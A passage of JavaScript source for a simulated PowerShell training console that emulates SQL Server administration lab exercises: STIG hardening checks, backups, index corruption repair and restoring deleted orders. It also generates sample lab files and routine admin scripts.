    if (/^revoke\s+connect\s+(from|to)\s+\[?guest\]?$/i.test(s)) {
      if (/^(master|tempdb)$/i.test(db)) throw new PSError('Invoke-Sqlcmd : Cannot disable access to the guest user in master or tempdb.');
      if (/^msdb$/i.test(db)) throw new PSError('Invoke-Sqlcmd : (The practice console stops here: SQL Server Agent and other features need guest in msdb. The STIG check leaves master, tempdb and msdb alone.)', 'unsupported');
      if (inst === 'def' && /^labapp$/i.test(db)) st.guest.labapp = false;
      return [];
    }
    var al = /^alter\s+login\s+\[?sa\]?\s+(disable|enable)$/i.exec(s);
    if (al) { if (inst === 'tools') st.toolsSaOff = /disable/i.test(al[1]); else if (/enable/i.test(al[1])) throw new PSError('Invoke-Sqlcmd : (The practice console won\'t turn sa back on: the STIG wants it disabled.)', 'unsupported'); return []; }
    if (/sys\.dm_exec_connections/i.test(s)) return w5Proj(s, [row({ session_id: 52, net_transport: 'TCP', auth_scheme: 'KERBEROS', encrypt_option: 'TRUE', client_net_address: '10.10.20.21' })]);
    if (/sys\.dm_database_encryption_keys/i.test(s)) return [];
    if (/sys\.dm_server_services/i.test(s)) {
      var nm = inst === 'tools' ? ['SQL Server (TOOLS)', 'SQL Server Agent (TOOLS)'] : ['SQL Server (MSSQLSERVER)', 'SQL Server Agent (MSSQLSERVER)'];
      return [row({ servicename: nm[0], startup_type_desc: 'Automatic', status_desc: 'Running', service_account: inst === 'tools' ? 'LAB\\svc-sqltools' : 'LAB\\svc-sql' }), row({ servicename: nm[1], startup_type_desc: 'Automatic', status_desc: 'Running', service_account: inst === 'tools' ? 'LAB\\svc-sqltools' : 'LAB\\svc-sqlagent' })];
    }
    return undefined;
  };
  function w5Split(q) { return q.split(/;|\s+(?=reconfigure\b)/i).map(function (x) { return x.trim(); }).filter(function (x) { return x && !/^go$/i.test(x); }); }
  function w5ToolsLog(q) {
    var lt = function (m) { return new Date(Date.now() - m * 60000); };
    var rows = [[60 * 24 * 41, 'Server', 'Microsoft SQL Server 2019 (RTM-CU22) (KB5027702) - 15.0.4322.2 (X64)'], [60 * 24 * 41, 'Server', 'Server is listening on [ \'any\' <ipv4> 50433].'], [60 * 24 * 41, 'Server', 'SQL Server is now ready for client connections. This is an informational message; no user action is required.'],
      [60 * 21, 'Backup', 'Database backed up. Database: OpsHistory, creation date(time): 2025/06/11(09:40:12), pages dumped: 81240.'], [60 * 17, 'spid61', 'Error: 547, Severity: 16, State: 0.'],
      [60 * 17, 'spid61', 'The DELETE statement conflicted with the REFERENCE constraint "FK_Alerts_Checks". The conflict occurred in database "OpsHistory", table "dbo.Alerts", column \'CheckID\'.']];
    var rl = /readerrorlog\s*\d*(?:\s*,\s*\d+)?(?:\s*,\s*n?'([^']*)')?(?:\s*,\s*n?'([^']*)')?/i.exec(q), s1 = rl && rl[1] ? rl[1].toLowerCase() : '', s2 = rl && rl[2] ? rl[2].toLowerCase() : '';
    return rows.filter(function (e) { var t = e[2].toLowerCase(); return (!s1 || t.indexOf(s1) >= 0) && (!s2 || t.indexOf(s2) >= 0); }).reverse().map(function (e) { return row({ LogDate: lt(e[0]), ProcessInfo: e[1], Text: e[2] }); });
  }
  var _sqlcmdW5 = COMMANDS['invoke-sqlcmd'].impl;
  COMMANDS['invoke-sqlcmd'].impl = function (b, input, ctx) {
    var self = this, srv = toStr(b.get('ServerInstance') || '') || curHost(this), verbose = b.sw('Verbose');
    var sm = /^([^\\,]+)(?:\\([^,]+))?(?:,\s*(\d+))?$/.exec(srv.trim()), host = sm ? sm[1].toLowerCase().split('.')[0] : '', inst = sm && sm[2] ? sm[2].toUpperCase() : '', port = sm ? sm[3] : null;
    var isSql01 = host === 'lab-sql01';
    if (!isSql01 || !sm) return _sqlcmdW5.call(this, b, input, ctx);
    var say = function (t) { if (verbose) self.emitText('VERBOSE: ' + t, 'warn'); };
    var qtext = b.has('Query') ? toStr(b.get('Query', 0)) : (b.pos.length ? toStr(b.get('', 0)) : '');
    if (!qtext && b.has('InputFile')) { var f0 = this.node(b.get('InputFile')); if (f0) qtext = f0.content; }
    var q = qtext.replace(/--[^\r\n]*/g, ' ').replace(/\s+/g, ' ').trim(), ql = q.toLowerCase(), db = toStr(b.get('Database') || 'master'), st = this.sql5();
    var tools = port === '50433' || (inst === 'TOOLS' && port);
    if (!tools && inst && inst !== 'MSSQLSERVER') {
      throw new PSError('Invoke-Sqlcmd : A network-related or instance-specific error occurred while establishing a connection to SQL Server. The server was not found or was not accessible. Verify that the instance name is correct and that SQL Server is configured to allow remote connections. (provider: SQL Network Interfaces, error: 26 - Error Locating Server/Instance Specified)' +
        (inst === 'TOOLS' ? ' (SQL Browser is disabled on LAB-SQL01, so clients can\'t look up the TOOLS instance\'s port. Connect with the port: LAB-SQL01,50433.)' : ''));
    }
    if (port && !tools && port !== '1433') throw new PSError('Invoke-Sqlcmd : A network-related or instance-specific error occurred while establishing a connection to SQL Server. The server was not found or was not accessible. (provider: TCP Provider, error: 0 - No connection could be made because the target machine actively refused it.) (Nothing listens on port ' + port + ' on LAB-SQL01.)');
    if (tools) {
      // ---- LAB-SQL01\TOOLS: SQL Server 2019, on a fixed port ----
      var tdbs = [['master', 'ONLINE', 'SIMPLE'], ['tempdb', 'ONLINE', 'SIMPLE'], ['model', 'ONLINE', 'FULL'], ['msdb', 'ONLINE', 'SIMPLE'], ['OpsHistory', 'ONLINE', 'FULL'], ['OpsStage', 'ONLINE', 'SIMPLE']];
      if (!tdbs.some(function (d) { return d[0].toLowerCase() === db.toLowerCase(); })) throw new PSError('Invoke-Sqlcmd : Cannot open database "' + db + '" requested by the login. The login failed.');
      if (!q) throw new PSError('Invoke-Sqlcmd needs a -Query.');
      var stmts = w5Split(q), out = [];
      for (var i = 0; i < stmts.length; i++) {
        var s = stmts[i], sl = s.toLowerCase(), r;
        if (/@@version/.test(sl)) r = row({ Column1: W5_TOOLS_VER });
        else if (/@@servername/.test(sl)) r = row({ Column1: 'LAB-SQL01\\TOOLS' });
        else if (/^select 1\b/.test(sl)) r = row({ Column1: 1 });
        else if (/serverproperty/.test(sl)) {
          var props = { productversion: '15.0.4322.2', productlevel: 'RTM', productupdatelevel: 'CU22', productupdatereference: 'KB5027702', edition: 'Standard Edition (64-bit)', machinename: 'LAB-SQL01', servername: 'LAB-SQL01\\TOOLS', instancename: 'TOOLS', isclustered: 0, ishadrenabled: 0 };
          var o = {}, re = /serverproperty\s*\(\s*n?'(\w+)'\s*\)(?:\s+as\s+\[?(\w+)\]?)?/gi, mm, k = 0;
          while ((mm = re.exec(s))) { k++; o[mm[2] || ('Column' + k)] = props[mm[1].toLowerCase()] !== undefined ? props[mm[1].toLowerCase()] : null; }
          r = row(o);
        } else if (/from sys\.databases/.test(sl) && !/backupset/.test(sl)) r = tdbs.map(function (d) { return row({ name: d[0], state_desc: d[1], recovery_model_desc: d[2] }); });
        else if (/backupset/.test(sl)) {
          var bk = function (n, hours, log) { var f = new Date(Date.now() - hours * 3600000); f.setMinutes(10, 0, 0); return row({ DatabaseName: n, LastFull: f, LastLog: log === null ? null : new Date(Date.now() - log * 60000), HoursSinceFull: Math.round((Date.now() - f.getTime()) / 3600000) }); };
          r = [bk('OpsHistory', 21, 20), bk('OpsStage', 21, null), bk('master', 21, null), bk('model', 21, null), bk('msdb', 21, null)];
        } else if (/sysjobhistory|sysjobs/.test(sl)) {
          var jt = new Date(Date.now() - 17 * 3600000); jt.setMinutes(0, 0, 0); var ok = new Date(Date.now() - 19 * 3600000); ok.setMinutes(0, 0, 0);
          var jr = [row({ JobName: 'OpsHistory - Purge old rows', RunTime: jt, Status: 'Failed', Message: 'Executed as user: LAB\\svc-sqltools. The DELETE statement conflicted with the REFERENCE constraint "FK_Alerts_Checks". The conflict occurred in database "OpsHistory", table "dbo.Alerts", column \'CheckID\'. [SQLSTATE 23000] (Error 547). The step failed.' }),
            row({ JobName: 'OpsHistory - Full backup', RunTime: ok, Status: 'Succeeded', Message: 'The job succeeded.' })];
          r = /run_status\s*=\s*0|failed/i.test(s) ? jr.slice(0, 1) : jr;
        } else if (/dm_os_volume_stats|xp_fixeddrives/.test(sl)) r = [row({ Drive: 'C:\\', TotalGB: 99.51, FreeGB: 58.31, PctFree: 58.6 }), row({ Drive: 'D:\\', TotalGB: 200.0, FreeGB: 44.0, PctFree: 22.0 }), row({ Drive: 'E:\\', TotalGB: 50.0, FreeGB: 31.2, PctFree: 62.4 })];
        else if (/readerrorlog/.test(sl)) r = w5ToolsLog(s);
        else if (/server_principals/.test(sl)) r = w5Proj(s, w5Filter(s, [['sa', 'SQL_LOGIN', st.toolsSaOff], ['LAB\\Lab Admins', 'WINDOWS_GROUP', false], ['LAB\\svc-sqltools', 'WINDOWS_LOGIN', false]].map(function (p) { return row({ name: p[0], type_desc: p[1], is_disabled: p[2] }); })));
        else {
          r = this.w5SqlStmt(s, 'tools', db, say);
          if (r === undefined) throw new PSError('Invoke-Sqlcmd : On LAB-SQL01\\TOOLS the practice console answers version, databases, backups, jobs, disk space, the error log, logins, settings (sys.configurations, sp_configure), audits and services. Try this one on your lab SQL Server.', 'unsupported');
        }
        out = out.concat(toArr(r));
      }
      return out;
    }
    // ---- the default instance ----
    if (!q) return _sqlcmdW5.call(this, b, input, ctx);
    var isArch = /^labarchive$/i.test(db) || /labarchive|invoicelines/i.test(q);
    var checkdb = /^dbcc checkdb\b/i.test(q);
    if (checkdb) {
      var cd = /checkdb\s*\(\s*\[?n?'?(\w+)/i.exec(q), cn = cd ? cd[1] : db, bad = /^labarchive$/i.test(cn) && !st.archFixed;
      if (!this.sqlDbs().some(function (d) { return d[0].toLowerCase() === cn.toLowerCase(); })) throw new PSError("Invoke-Sqlcmd : Database '" + cn + "' does not exist. Make sure that the name is entered correctly.");
      if (/repair_(allow_data_loss|rebuild|fast)/i.test(q)) throw new PSError('Invoke-Sqlcmd : Repair statement not processed. Database needs to be in single user mode. (Repairs are a last resort: restore from a good backup, or fix what CHECKDB names, first.)');
      var rows5 = w5CheckdbRows(cn, bad), noinfo = /no_infomsgs/i.test(q);
      if (/tableresults/i.test(q)) return noinfo ? rows5.filter(function (x) { return x.Level > 10 || (bad && x.Error !== 8990); }) : rows5;
      if (!bad) return _sqlcmdW5.call(this, b, input, ctx);
      say("DBCC results for 'LabArchive'.");
      self.nonTerm('Invoke-Sqlcmd : ' + rows5[0].MessageText, ctxFor(b));
      self.nonTerm('Invoke-Sqlcmd : ' + rows5[1].MessageText, ctxFor(b));
      say(rows5[2].MessageText); say(rows5[3].MessageText); say(rows5[4].MessageText);
      say('DBCC execution completed. If DBCC printed error messages, contact your system administrator.');
      return [];
    }
    if (/suspect_pages/i.test(q)) {
      if (/^delete\b/i.test(q)) { var n0 = st.suspect.length; if (/database_id\s*=\s*(\d+)/i.exec(q)) { var did = Number(/database_id\s*=\s*(\d+)/i.exec(q)[1]); st.suspect = st.suspect.filter(function (x) { return x.database_id !== did; }); } else st.suspect = []; say('(' + (n0 - st.suspect.length) + ' rows affected)'); return []; }
      return st.suspect.map(function (x) { var o = { database_id: x.database_id }; if (/db_name/i.test(q)) o[(/db_name\s*\([^)]*\)\s+as\s+\[?(\w+)/i.exec(q) || [])[1] || 'DatabaseName'] = 'LabArchive'; o.file_id = x.file_id; o.page_id = x.page_id; o.event_type = x.event_type; o.error_count = x.error_count; o.last_update_date = x.last_update_date; return row(o); });
    }
    if (/object_name\s*\(\s*1977058079\s*\)/i.test(q)) { var on = {}; on[(/object_name\s*\([^)]*\)\s+as\s+\[?(\w+)/i.exec(q) || [])[1] || 'Column1'] = /^labarchive$/i.test(db) ? 'InvoiceLines' : null; return row(on); }
    if (isArch && /sys\.indexes/i.test(q)) {
      if (!/^labarchive$/i.test(db)) throw new PSError("Invoke-Sqlcmd : Invalid object name 'dbo.InvoiceLines'. (It's in LabArchive: add -Database LabArchive.)");
      return w5Proj(q, [[1, 'PK_InvoiceLines', 'CLUSTERED', false], [2, 'IX_InvoiceLines_InvoiceId', 'NONCLUSTERED', st.ixDisabled]].map(function (x) { return row({ TableName: 'InvoiceLines', index_id: x[0], name: x[1], type_desc: x[2], is_disabled: x[3] }); }));
    }
    var ai = /^alter index \[?(\w+)\]? on \[?(?:dbo\]?\.\[?)?(\w+)\]? (disable|rebuild)/i.exec(q);
    if (ai && /invoicelines/i.test(ai[2])) {
      if (!/^labarchive$/i.test(db)) throw new PSError("Invoke-Sqlcmd : Cannot find the object \"" + ai[2] + "\" because it does not exist or you do not have permissions. (It's in LabArchive: add -Database LabArchive.)");
      if (/^pk_invoicelines$/i.test(ai[1])) throw new PSError('Invoke-Sqlcmd : (The damage is in index ID 2, IX_InvoiceLines_InvoiceId. Leave the clustered index, which holds the table\'s data, alone.)', 'unsupported');
      if (!/^ix_invoicelines_invoiceid$/i.test(ai[1])) throw new PSError("Invoke-Sqlcmd : Cannot find index '" + ai[1] + "' on table 'dbo.InvoiceLines'.");
      if (/disable/i.test(ai[3])) { st.ixDisabled = true; say("Warning: Index 'IX_InvoiceLines_InvoiceId' on table 'InvoiceLines' was disabled."); return []; }
      if (!st.ixDisabled && !st.archFixed) {
        st.suspect[0] && (st.suspect[0].error_count++, st.suspect[0].last_update_date = new Date());
        throw new PSError("Invoke-Sqlcmd : SQL Server detected a logical consistency-based I/O error: incorrect checksum (expected: 0x4a3f12c9; actual: 0x4a3f52c9). It occurred during a read of page (1:4520) in database ID 7 at offset 0x00000002350000 in file 'D:\\SQLData\\LabArchive.mdf'. Additional messages in the SQL Server error log or system event log may provide more detail. This is a severe error condition that threatens database integrity and must be corrected immediately. Complete a full database consistency check (DBCC CHECKDB). (A rebuild reads the old, damaged index. Disable it first, so the rebuild reads the table instead.)");
      }
      st.ixDisabled = false; st.archFixed = true; return [];
    }
    if (/readerrorlog/i.test(q)) {
      var res = toArr(_sqlcmdW5.call(this, b, input, ctx)), rl = /readerrorlog\s*(\d+)?(?:\s*,\s*(\d+))?(?:\s*,\s*n?'([^']*)')?(?:\s*,\s*n?'([^']*)')?/i.exec(q);
      if (rl && Number(rl[1] || 0) === 0 && Number(rl[2] || 1) === 1) {
        var s1 = (rl[3] || '').toLowerCase(), s2 = (rl[4] || '').toLowerCase(), mine = [];
        var msg824 = "SQL Server detected a logical consistency-based I/O error: incorrect checksum (expected: 0x4a3f12c9; actual: 0x4a3f52c9). It occurred during a read of page (1:4520) in database ID 7 at offset 0x00000002350000 in file 'D:\\SQLData\\LabArchive.mdf'. Additional messages in the SQL Server error log or system event log may provide more detail. This is a severe error condition that threatens database integrity and must be corrected immediately. Complete a full database consistency check (DBCC CHECKDB).";
        [st.firstError, new Date(st.firstError.getTime() + 41 * 60000)].forEach(function (d) { mine.push(row({ LogDate: d, ProcessInfo: 'spid88', Text: 'Error: 824, Severity: 24, State: 2.' }), row({ LogDate: d, ProcessInfo: 'spid88', Text: msg824 })); });
        mine = mine.filter(function (r) { var t = r.Text.toLowerCase(); return (!s1 || t.indexOf(s1) >= 0) && (!s2 || t.indexOf(s2) >= 0); });
        res = res.concat(mine).sort(function (a, c) { return a.LogDate - c.LogDate; });
      }
      return res;
    }
    if (/backupset/i.test(q) && !/backupmediafamily/i.test(q)) {
      var rr = _sqlcmdW5.call(this, b, input, ctx);
      if (isArr(rr) && rr.length && rr[0].DatabaseName !== undefined && rr[0].HoursSinceFull !== undefined && !rr.some(function (x) { return /^labarchive$/i.test(x.DatabaseName); })) {
        var af = new Date(Date.now() - 20 * 3600000); af.setMinutes(30, 0, 0); rr.push(row({ DatabaseName: 'LabArchive', LastFull: af, LastLog: null, HoursSinceFull: Math.round((Date.now() - af.getTime()) / 3600000) }));
      }
      return rr;
    }
    // ---- copying the lost open orders back from a restored copy ----
    var cp = /^update\b.*\bset\b.*status.*\bfrom\b.*orders.*\bjoin\s+\[?(\w+)\]?\.(?:\[?dbo\]?)?\.\[?orders\]?/i.exec(q) || /^insert\s+into\s+(?:\[?labapp\]?\.)?\[?dbo\]?\.\[?orders\]?.*\bfrom\s+\[?(\w+)\]?\.(?:\[?dbo\]?)?\.\[?orders\]?/i.exec(q);
    if (cp) {
      var target = (/^update\s+(\w+)/i.exec(q) || [])[1], tdb = /labapp\.(?:\[?dbo\]?)?\.\[?orders\]?/i.test(q.replace(new RegExp(cp[1] + '\\.', 'ig'), '')) ? 'LabApp' : db;
      if (!/^labapp$/i.test(tdb)) throw new PSError('Invoke-Sqlcmd : (Copy the orders into LabApp: run this with -Database LabApp, or name LabApp.dbo.Orders.)', 'unsupported');
      var s3 = this.sql3(), src = s3.restores[cp[1].toLowerCase()];
      if (!src) throw new PSError("Invoke-Sqlcmd : Invalid object name '" + cp[1] + ".dbo.Orders'. (Restore a copy of LabApp first, like LabApp_Restore, stopped before the mistake.)");
      if (src.state !== 'ONLINE') throw new PSError("Invoke-Sqlcmd : Database '" + cp[1] + "' cannot be opened. It is in the middle of a restore.");
      if (s3.blocker) throw new PSError("Invoke-Sqlcmd : The transaction log for database 'LabApp' is full due to 'ACTIVE_TRANSACTION'. (Fix what's holding the log first.)");
      var n = src.asOf.getTime() < s3.mistake.getTime() ? 312 : 0, upd = /^update/i.test(q);
      if (upd) {
        say('(0 rows affected)');
        self.emitText('(0 rows: the cleanup deleted the open orders, so there is nothing in LabApp to update. Copy the missing rows across with INSERT ... SELECT ... WHERE NOT EXISTS.)', 'note');
        return [];
      }
      if (!/not exists|left join|not in/i.test(q) && st.copied) throw new PSError("Invoke-Sqlcmd : Violation of PRIMARY KEY constraint 'PK_Orders'. Cannot insert duplicate key in object 'dbo.Orders'. The duplicate key value is (48120). The statement has been terminated.");
      if (st.copied) n = 0;
      if (n) st.copied = true;
      say('(' + n + ' rows affected)');
      if (!n && !st.copied) self.emitText('(0 rows: the restored copy has no open orders either. Was it stopped before the mistake?)', 'note');
      return [];
    }
    if (st.copied && /orders/i.test(q) && /count\(\*\)/i.test(q) && (/^labapp$/i.test(db) || /labapp\.(dbo)?\.orders/i.test(q))) {
      var oo = {}, ac = /\bas\s+\[?(\w+)\]?/i.exec(q); oo[ac ? ac[1] : 'Column1'] = /status\s*=\s*n?'open'/i.test(q) ? 312 : 1250; return row(oo);
    }
    var stmts2 = w5Split(q), first = this.w5SqlStmt(stmts2[0], 'def', db, say);
    if (first !== undefined) {
      var all = toArr(first);
      for (var j = 1; j < stmts2.length; j++) { var rj = this.w5SqlStmt(stmts2[j], 'def', db, say); if (rj === undefined) throw new PSError('Invoke-Sqlcmd : Run that statement on its own.', 'unsupported'); all = all.concat(toArr(rj)); }
      // A quick connection check through the normal path, so the usual login rules apply.
      var bc = Object.create(b); bc.get = function (nn, p) { return /^query$/i.test(nn) ? 'SELECT 1' : b.get(nn, p); }; bc.has = function (nn) { return /^query$/i.test(nn) ? true : b.has(nn); };
      _sqlcmdW5.call(this, bc, input, ctx);
      return all;
    }
    return _sqlcmdW5.call(this, b, input, ctx);
  };
  // Files for the SQL lessons.
  var _makeFsW5s = makeFs;
  makeFs = function () {
    var fs = _makeFsW5s();
    function dir(p, age) { if (!fs[p.toLowerCase()]) fs[p.toLowerCase()] = { type: 'dir', path: p, mtime: daysAgo(age || 10, 9), ctime: daysAgo(300, 9) }; }
    function file(p, content, age) { var d = daysAgo(age === undefined ? 1 : age, 11); fs[p.toLowerCase()] = { type: 'file', path: p, content: content || '', mtime: d, ctime: d }; }
    dir('C:\\Lab\\SQL', 2); dir('C:\\Lab\\Notes', 2); dir('C:\\ProgramData\\LabApp', 30); dir('C:\\ProgramData\\LabApp\\Logs', 30);
    file('C:\\Lab\\SQL\\approved-builds.csv', ['Product,Major,ApprovedBuild,ApprovedOn,Notes', 'SQL Server 2022,16,16.0.4165.4,2026-12-01,Lab example: the build the team tested and approved this quarter', 'SQL Server 2019,15,15.0.4415.2,2026-12-01,Lab example: the build the team tested and approved this quarter'].join('\r\n') + '\r\n', 19);
    file('C:\\Lab\\SQL\\instances.csv', ['Name,Connect,Owner,Notes', 'LAB-SQL01,LAB-SQL01,DBA team,LabApp and LabReports', 'LAB-SQL01\\TOOLS,"LAB-SQL01,50433",DBA team,Monitoring history (fixed port; SQL Browser is off)', 'LAB-SQL02,LAB-SQL02,DBA team,Old reporting server'].join('\r\n') + '\r\n', 60);
    var now = new Date(), mistake = new Date(now.getTime() - 3 * 3600000 - 7 * 60000), hm = function (d) { return fmtDate(d, 'h:mm tt'); };
    file('C:\\Lab\\Notes\\INC-order-screens.txt', ['Incident: LabApp order screens time out', '', 'Reported by: the LabApp team (app owner: Priya Shah), 20 minutes ago', '',
      'Users on both web servers say the order screens hang and then show "The request timed out". Some screens work, some don\'t.', 'They also say the Open Orders list has been empty since about ' + hm(mistake) + ', and wonder if it\'s related.', '',
      'Ask: find the cause, fix it, get anything lost back, and tell Priya when to test.', 'Changes on LAB-SQL01 need an OK from Dana Ortiz (DBA lead) in this ticket first.'].join('\r\n') + '\r\n', 0);
    fs['c:\\lab\\notes\\inc-order-screens.txt'].mtime = fs['c:\\lab\\notes\\inc-order-screens.txt'].ctime = new Date(now.getTime() - 20 * 60000);
    var t = function (mins) { return fmtDate(new Date(now.getTime() - mins * 60000), 'yyyy-MM-dd HH:mm:ss'); };
    file('C:\\ProgramData\\LabApp\\Logs\\LabApp-' + fmtDate(now, 'yyyyMMdd') + '.log', [
      t(215) + ' INFO  OpenOrders: query returned 312 rows', t(196) + ' INFO  OpenOrders: query returned 312 rows',
      t(186) + ' INFO  OpenOrders: query returned 0 rows', t(160) + ' INFO  OpenOrders: query returned 0 rows',
      t(52) + ' ERROR CustomersController: System.Data.SqlClient.SqlException (0x80131904): Execution Timeout Expired.  The timeout period elapsed prior to completion of the operation or the server is not responding. ---> The wait operation timed out',
      t(41) + " ERROR OrdersController: System.Data.SqlClient.SqlException (0x80131904): The transaction log for database 'LabApp' is full due to 'ACTIVE_TRANSACTION'.",
      t(30) + ' ERROR CustomersController: System.Data.SqlClient.SqlException (0x80131904): Execution Timeout Expired.  The timeout period elapsed prior to completion of the operation or the server is not responding.',
      t(12) + ' INFO  OpenOrders: query returned 0 rows'].sort().join('\r\n') + '\r\n', 0);
    return fs;
  };
  // ---- r6: files for PowerShell 7 Sessions 6 to 10 and the optional extras ----
  var _makeFsR6 = makeFs;
  makeFs = function () {
    var fs = _makeFsR6();
    function dir(p, age) { if (!fs[p.toLowerCase()]) fs[p.toLowerCase()] = { type: 'dir', path: p, mtime: daysAgo(age || 10, 9), ctime: daysAgo(300, 9) }; }
    function file(p, lines, age) { var d = daysAgo(age === undefined ? 3 : age, 10); fs[p.toLowerCase()] = { type: 'file', path: p, content: lines.join('\r\n') + '\r\n', mtime: d, ctime: d }; }
    dir('C:\\Lab\\PS7', 3); dir('C:\\Lab\\PS7\\Scripts', 3); dir('C:\\Lab\\Extras', 3);
    file('C:\\Lab\\PS7\\Scripts\\Get-DiskReport.ps1', [
      '# Nightly disk report for the web servers (lab example)',
      "$servers = Get-Content -Path C:\\Lab\\servers.txt",
      'Get-WmiObject -Class Win32_LogicalDisk -Filter "DriveType=3" -ComputerName $servers |',
      '    Select-Object -Property PSComputerName, DeviceID, @{ n = \'FreeGB\'; e = { [math]::Round($_.FreeSpace / 1GB, 1) } } |',
      '    Export-Csv -Path C:\\Lab\\Reports\\disk.csv -NoTypeInformation'], 40);
    file('C:\\Lab\\PS7\\Scripts\\Send-DiskAlert.ps1', [
      '# Mails the on-call address when a drive is low (lab example)',
      "$low = Import-Csv -Path C:\\Lab\\Reports\\disk.csv | Where-Object { [double]$_.FreeGB -lt 10 }",
      "if ($low) {",
      "    Send-MailMessage -SmtpServer smtp.lab.local -From 'reports@lab.local' -To 'oncall@lab.local' -Subject 'Low disk' -Body ($low | Out-String)",
      '}'], 40);
    file('C:\\Lab\\PS7\\Scripts\\Restart-LabApp.ps1', [
      '# Recycles the LabApp pool on one server (lab example)',
      'param([Parameter(Mandatory)][string]$ComputerName)',
      'Invoke-Command -ComputerName $ComputerName -ScriptBlock {',
      '    Import-Module WebAdministration',
      '    Restart-WebAppPool -Name LabAppPool',
      '}'], 20);
    file('C:\\Lab\\PS7\\Scripts\\Get-ServiceState.ps1', [
      '# Checks the web services on each server (lab example)',
      "$servers = Get-Content -Path C:\\Lab\\servers.txt",
      "Get-Service -Name W3SVC, WAS -ComputerName $servers | Select-Object -Property MachineName, Name, Status"], 25);
    file('C:\\Lab\\PS7\\Scripts\\Start-NightlyChecks.ps1', [
      '# Runs the nightly checks in parallel (lab example, written years ago)',
      'workflow Start-NightlyChecks {',
      '    param([string[]]$ComputerName)',
      '    foreach -parallel ($c in $ComputerName) {',
      '        InlineScript { Test-Connection -ComputerName $using:c -Count 1 -Quiet }',
      '    }',
      '}'], 400);
    file('C:\\Lab\\PS7\\Scripts\\Export-LocalAdmins.ps1', [
      '# Lists local Administrators on each server for the monthly audit (lab example)',
      "$servers = Get-Content -Path C:\\Lab\\servers.txt",
      'Invoke-Command -ComputerName $servers -ScriptBlock { Get-LocalGroupMember -Group Administrators } |',
      '    Select-Object -Property PSComputerName, Name, ObjectClass |',
      '    Out-File -FilePath C:\\Lab\\Reports\\local-admins.txt'], 30);
    file('C:\\Lab\\PS7\\Scripts\\Get-CertExpiry.ps1', [
      '# Certificates that expire in the next 60 days (lab example)',
      "$servers = Get-Content -Path C:\\Lab\\servers.txt",
      'Invoke-Command -ComputerName $servers -ScriptBlock {',
      '    Get-ChildItem -Path Cert:\\LocalMachine\\My | Where-Object { $_.NotAfter -lt (Get-Date).AddDays(60) }',
      '} | Select-Object -Property PSComputerName, Subject, NotAfter, Thumbprint'], 15);
    file('C:\\Lab\\PS7\\web-baseline.psd1', [
      '# How every lab web server should look. Change this file, not the servers.',
      '@{',
      '    Services = @(',
      "        @{ Name = 'W3SVC';          Status = 'Running'; StartType = 'Automatic' }",
      "        @{ Name = 'WAS';            Status = 'Running'; StartType = 'Manual' }",
      "        @{ Name = 'Spooler';        Status = 'Stopped'; StartType = 'Disabled' }",
      "        @{ Name = 'RemoteRegistry'; Status = 'Stopped'; StartType = 'Disabled' }",
      '    )',
      '    Features = @(',
      "        @{ Name = 'Web-Server';       Installed = $true }",
      "        @{ Name = 'Web-Http-Logging'; Installed = $true }",
      "        @{ Name = 'Web-Http-Tracing'; Installed = $true }",
      '    )',
      '}'], 2);
    file('C:\\Lab\\PS7\\release-notes-sample.md', [
      '# PowerShell 7.x release notes (SAMPLE: made up for the lab, not real release notes)',
      '',
      '## Breaking changes',
      '- Breaking: a parameter alias on a file cmdlet was removed.',
      '- Breaking: an experimental feature became the default behavior.',
      '',
      '## Engine updates',
      '- Faster startup on Windows.',
      '- New tab completion for more parameters.',
      '',
      '## Cmdlet updates',
      '- A new parameter on a web cmdlet for retry handling.',
      '- Deprecated: an old switch now writes a warning.',
      '',
      '## Security',
      '- Updated to the latest .NET servicing release.'], 1);
    file('C:\\Lab\\Extras\\Get-DiskFree.ps1', [
      'function Get-DiskFree {',
      '    <#',
      '    .SYNOPSIS',
      '    Percent free for one drive size and free amount.',
      '    #>',
      '    param(',
      '        [Parameter(Mandatory)][double]$SizeGB,',
      '        [Parameter(Mandatory)][double]$FreeGB',
      '    )',
      '    if ($SizeGB -le 0) { throw "SizeGB must be more than 0." }',
      '    [math]::Round($FreeGB / $SizeGB * 100, 1)',
      '}'], 2);
    file('C:\\Lab\\Extras\\Remove-OldReport.ps1', [
      'function Remove-OldReport {',
      '    param($Path, $Days)',
      '    $password = "Not-A-Real-Passw0rd!"',
      '    gci $Path | ? { $_.LastWriteTime -lt (Get-Date).AddDays(-$Days) } | rm',
      '    Write-Host "Done"',
      '}'], 2);
    return fs;
  };

  var PSSim = {
    createSession: function (opts) { return new Session(opts); },
    parseCheck: function (code) {
      // Returns null if the code parses, or the parser's message if it doesn't.
      try { new Parser(tokenize(code)).parseProgram(); return null; }
      catch (e) { if (e instanceof PSError) return e.message; return String(e && e.message || e); }
    },
    version: '1.1',
    aliases: ALIASES,
    unsupported: UNSUPPORTED,
    commandNames: function () { return Object.keys(COMMANDS).map(function (k) { return COMMANDS[k].name; }); },
    hasCommand: function (n) { n = String(n).toLowerCase(); var leaf = n.replace(/^["']|["']$/g, '').replace(/^.*[\\\/]/, '').replace(/\.exe$/, ''); return !!(COMMANDS[n] || ALIASES[n] || (leaf !== n && COMMANDS[leaf] && COMMANDS[leaf].app)); }
  };
  if (typeof module !== 'undefined' && module.exports) module.exports = PSSim; else root.PSSim = PSSim;
})(typeof window !== 'undefined' ? window : this);
